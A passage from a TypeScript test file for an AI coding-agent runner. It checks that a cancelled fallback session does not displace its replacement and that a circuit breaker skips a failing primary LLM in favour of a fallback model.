  it("a stale fallback session never takes the slot of the run that replaced it", async () => {
    const { createAgentSession } = await import("@earendil-works/pi-coding-agent");
    mockSession.prompt.mockImplementationOnce(failingPrompt("500 status code (no body)"));
    const replacement = { abort: vi.fn(async () => {}) };
    (createAgentSession as any)
      .mockImplementationOnce(async (opts: any) => {
        createAgentSessionCalls.push(opts);
        return { session: mockSession, extensionsResult: {} };
      })
      .mockImplementationOnce(async (opts: any) => {
        createAgentSessionCalls.push(opts);
        // A replacement launch cancels this run and registers its own session
        // while the fallback session is still being created.
        await runner.cancel("inc-001");
        (runner as any).activeSessions.set("inc-001", replacement);
        return { session: mockSession, extensionsResult: {} };
      });
    const result = await runner.execute(
      makeExecuteParams({ llmSettings: primary, fallbackLlmSettings: fallback }),
    );
    expect(result.error).toBe("Execution cancelled");
    expect((runner as any).activeSessions.get("inc-001")).toBe(replacement);
  });

  it("skips the primary while the circuit breaker is open", async () => {
    const { FAILURE_THRESHOLD } = await import("../src/llm-fallback.js");
    for (let i = 0; i < FAILURE_THRESHOLD; i++) {
      mockSession.prompt.mockImplementationOnce(failingPrompt("500 status code (no body)"));
      await runner.execute(makeExecuteParams({ llmSettings: primary, fallbackLlmSettings: fallback }));
    }
    createAgentSessionCalls = [];
    const onOutput = vi.fn();
    const result = await runner.execute(
      makeExecuteParams({ llmSettings: primary, fallbackLlmSettings: fallback, onOutput }),
    );
    expect(createAgentSessionCalls).toHaveLength(1);
    expect(createAgentSessionCalls[0].model.id).toBe("openai/gpt-5.5");
    expect(result.llm_fallback_reason).toBe("primary skipped: circuit breaker open");
    expect(onOutput.mock.calls.map((c) => c[0]).join("")).toContain("skipped (failed 3 times in a row");
  });
});
